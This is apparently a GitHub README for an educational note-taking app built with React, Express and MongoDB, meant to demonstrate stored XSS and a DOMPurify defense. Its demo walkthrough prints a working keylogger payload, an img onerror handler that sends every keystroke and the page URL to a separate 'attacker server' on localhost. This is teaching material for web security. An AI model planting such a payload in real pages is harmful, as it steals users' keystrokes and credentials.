# Note Taking App

A full-stack note-taking application built with React, Node.js/Express, and MongoDB. It supports user authentication, rich HTML notes with pagination, and includes an educational XSS vulnerability demonstration paired with a DOMPurify sanitization defense — making it a practical reference for modern web security concepts.

## Features

- **User Authentication:** Register and log in with hashed passwords (bcrypt) and JWT tokens; only logged-in users can create, edit, or delete notes
- **Note CRUD:** Create, read, update, and delete notes with full inline editing (Save/Cancel)
- **Rich HTML Content:** Notes support HTML formatting (`<b>`, `<i>`, `<img>`, etc.) rendered safely
- **Author Authorization:** Edit and Delete controls are only visible to the note's original author
- **Server-side Pagination:** 10 notes per page, sorted newest first
- **Client-side Caching:** Frontend caches a 5-page window with smart background prefetching to minimize API calls
- **XSS Demonstration:** Inject a keylogger payload via a malicious HTML note to observe a real XSS attack
- **Attacker Server:** Receives and logs captured keystrokes (key, timestamp, URL, target element, IP, user-agent) to `keylog.txt`
- **DOMPurify Sanitization:** Toggle-able defense layer that strips dangerous HTML while preserving safe formatting
- **Request Logging:** All backend requests are logged to `log.txt` via middleware

## Installation

### Prerequisites

- Node.js v16+
- MongoDB running locally or a MongoDB Atlas connection string
- npm

### Clone and install

```bash
git clone https://github.com/tokerido/Note-Taking-App.git
cd Note-Taking-App

# Install backend dependencies
cd backend
npm install

# Install frontend dependencies
cd ../frontend
npm install

cd ..
```

## Configuration

### Backend — create `backend/.env`

```env
MONGODB_CONNECTION_URL=mongodb://localhost:27017/notes-app
PORT=3001
NODE_ENV=dev
```

For MongoDB Atlas, replace the URL with your Atlas connection string.

### Frontend — `frontend/.env` (already committed)

```env
REACT_APP_NOTES_URL=http://localhost:3001/api
```

## Usage

Open three separate terminals:

```bash
# Terminal 1 — Backend API (port 3001)
cd backend
npm run dev

# Terminal 2 — Attacker server (port 8000, for XSS demo)
node attacker_server.js

# Terminal 3 — Frontend (port 3000)
cd frontend
npm run dev
```

Open **http://localhost:3000** in your browser.

### XSS Demo walkthrough

1. Register an account and log in.
2. Click **Disable Sanitizer** (the toggle button) to turn off DOMPurify.
3. Create a note with this payload as content:

   ```html
   <img src=x onerror="
     document.addEventListener('keydown', e =>
       fetch('http://localhost:8000/log', {
         method: 'POST',
         headers: {'Content-Type': 'application/json'},
         body: JSON.stringify({key: e.key, url: location.href})
       })
     )
   ">
   ```

4. Save the note and start typing anywhere on the page — keystrokes appear in `keylog.txt`.
5. Click **Enable Sanitizer** to turn DOMPurify back on. Reload the note — the payload is neutralized.

## Project Structure

```
Note-Taking-App/
├── backend/
│   ├── config/
│   │   └── db.ts                  # MongoDB connection
│   ├── controllers/
│   │   ├── notesController.ts     # Request handlers for notes
│   │   └── userController.ts     # Request handlers for users
│   ├── middlewares/
│   │   ├── authenticator.ts      # JWT validation middleware
│   │   └── logger.ts             # Request logger → log.txt
│   ├── models/
│   │   ├── note.ts               # Mongoose Note schema
│   │   └── user.ts               # Mongoose User schema
│   ├── routes/
│   │   ├── notesRoutes.ts        # /api/notes endpoints
│   │   └── usersRoutes.ts        # /api/users + /api/login endpoints
│   ├── services/
│   │   ├── notesService.ts       # Business logic for notes
│   │   └── usersService.ts       # Business logic for users
│   ├── tests/
│   │   └── crud.test.ts          # Jest tests
│   ├── utils/
│   │   └── errorHandler.ts       # Centralized error handling
│   ├── expressApp.ts             # Express app configuration
│   └── server.ts                 # Server entry point
│
├── frontend/
│   ├── src/
│   │   ├── components/
│   │   │   ├── CreateUserForm.tsx # Registration form
│   │   │   ├── LoginForm.tsx      # Login form
│   │   │   ├── NotesList.tsx      # Notes list with inline editing
│   │   │   ├── Pagination.tsx     # Custom pagination (no external libs)
│   │   │   └── sanitizeHtml.ts   # DOMPurify sanitization helper
│   │   ├── contexts/
│   │   │   └── NotesContext.tsx   # Global state (useReducer + Context)
│   │   ├── types.ts               # TypeScript interfaces
│   │   └── App.tsx                # Router and top-level layout
│   └── playwright-tests/
│       └── test.spec.ts           # End-to-end tests (CRUD + XSS)
│
├── attacker_server.js             # Keystroke logging server (port 8000)
├── keylog.txt                     # Captured keystrokes (generated at runtime)
└── README.md
```

## Tech Stack

| Layer | Technology |
|-------|-----------|
| Frontend | React 19, React Router DOM, Vite, TypeScript |
| State management | React Context + useReducer |
| HTTP client | Axios |
| XSS defense | DOMPurify |
| Backend | Node.js, Express, TypeScript |
| Database | MongoDB, Mongoose |
| Authentication | JWT (jsonwebtoken), bcrypt |
| Backend testing | Jest |
| Frontend testing | Playwright |
| Linting | ESLint with TypeScript support |

## Testing

### Backend (Jest)

```bash
cd backend
npm test
```

### Frontend (Playwright)

```bash
cd frontend

# Run all tests
npm test

# Run only CRUD tests
npm run test_crud

# Run only XSS tests
npm run test_xss
```

The Playwright suite covers: note CRUD, pagination, page caching, user registration/login, XSS injection with sanitizer OFF, XSS blocked with sanitizer ON, author-only edit/delete, error handling, and accessibility.

## License

MIT
